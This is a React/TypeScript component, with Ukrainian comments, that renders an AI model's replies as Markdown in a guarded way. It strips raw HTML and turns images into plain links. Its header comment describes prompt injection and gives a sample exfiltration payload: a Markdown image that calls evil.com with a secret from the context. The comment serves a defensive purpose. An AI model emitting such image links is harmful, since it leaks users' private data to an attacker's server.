"use client";

// Тема 6 — безпечний Markdown для відповідей моделі.
//
// Модель відповідає Markdown-ом (**жирний**, списки, ```код```). Без рендеру користувач бачить
// сирі зірочки. Але текст моделі — НЕДОВІРЕНИЙ: на нього впливає користувач і результати tools
// (prompt injection). Тому:
//   • сирий HTML вимкнено (skipHtml): <script>, <img onerror>, <iframe> просто зникають;
//   • небезпечні URL (javascript:, data:) ріже defaultUrlTransform react-markdown;
//   • ЗОБРАЖЕННЯ ВИМКНЕНО: ![](https://evil.com/?q=<секрет із контексту>) — класичний канал
//     витоку даних. Браузер сам зробить GET на чужий сервер, щойно картинка відрендериться.
//     Показуємо замість неї звичайне посилання — клік робить людина, а не браузер.
//   • посилання відкриваються в новій вкладці з rel="noopener noreferrer nofollow".
import { useRef, useState, type ComponentProps } from "react";
import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";

type Props = { text: string; streaming?: boolean; className?: string };

export function Markdown({ text, streaming = false, className = "" }: Props) {
  return (
    <div className={`md ${streaming ? "md-streaming" : ""} ${className}`}>
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={components} skipHtml>
        {streaming ? completeInline(text) : text}
      </ReactMarkdown>
    </div>
  );
}

/**
 * Під час стріму Markdown НЕЗАВЕРШЕНИЙ. Незакритий ```-блок — не проблема: за CommonMark він
 * і так триває до кінця тексту (перевірено). Проблема — інлайн-розмітка: прийшло «Це **важл»,
 * і користувач бачить сирі зірочки, а в наступному чанку текст раптом стає жирним (стрибок).
 * Тимчасово закриваємо відкриту пару в ОСТАННЬОМУ рядку. Після стріму рендеримо як є.
 */
export function completeInline(text: string): string {
  const fences = text.match(/^\s*```/gm)?.length ?? 0;
  if (fences % 2 === 1) return text; // зараз пишеться код — там зірочки й бектики буквальні
  const lastLine = text.slice(text.lastIndexOf("\n") + 1);
  if ((lastLine.match(/\*\*/g)?.length ?? 0) % 2 === 1) return `${text}**`;
  if ((lastLine.match(/`/g)?.length ?? 0) % 2 === 1) return `${text}\``;
  return text;
}

const components: Components = {
  a: ({ href, children }) => (
    <a href={href} target="_blank" rel="noopener noreferrer nofollow">
      {children}
    </a>
  ),
  // Не <img>: див. коментар угорі. alt + адреса — людина сама вирішить, чи відкривати.
  img: ({ src, alt }) => (
    <a href={typeof src === "string" ? src : undefined} target="_blank" rel="noopener noreferrer nofollow">
      🖼 {alt || "зображення"}
    </a>
  ),
  pre: CodeBlock,
};

function CodeBlock({ children }: ComponentProps<"pre">) {
  const ref = useRef<HTMLPreElement>(null);
  return (
    <div className="md-code">
      <CopyButton getText={() => ref.current?.innerText ?? ""} className="md-code-copy" />
      <pre ref={ref}>{children}</pre>
    </div>
  );
}

/** Кнопка «Копіювати» зі станом «Скопійовано». Clipboard API лише з обробника кліку і лише на https/localhost. */
export function CopyButton({
  getText,
  className = "",
  label = "Копіювати",
}: {
  getText: () => string;
  className?: string;
  label?: string;
}) {
  const [state, setState] = useState<"idle" | "done" | "fail">("idle");
  async function copy() {
    try {
      await navigator.clipboard.writeText(getText());
      setState("done");
    } catch {
      setState("fail");
    }
    setTimeout(() => setState("idle"), 1500);
  }
  return (
    <button type="button" onClick={copy} className={className} aria-live="polite">
      {state === "done" ? "Скопійовано" : state === "fail" ? "Не вдалося" : label}
    </button>
  );
}
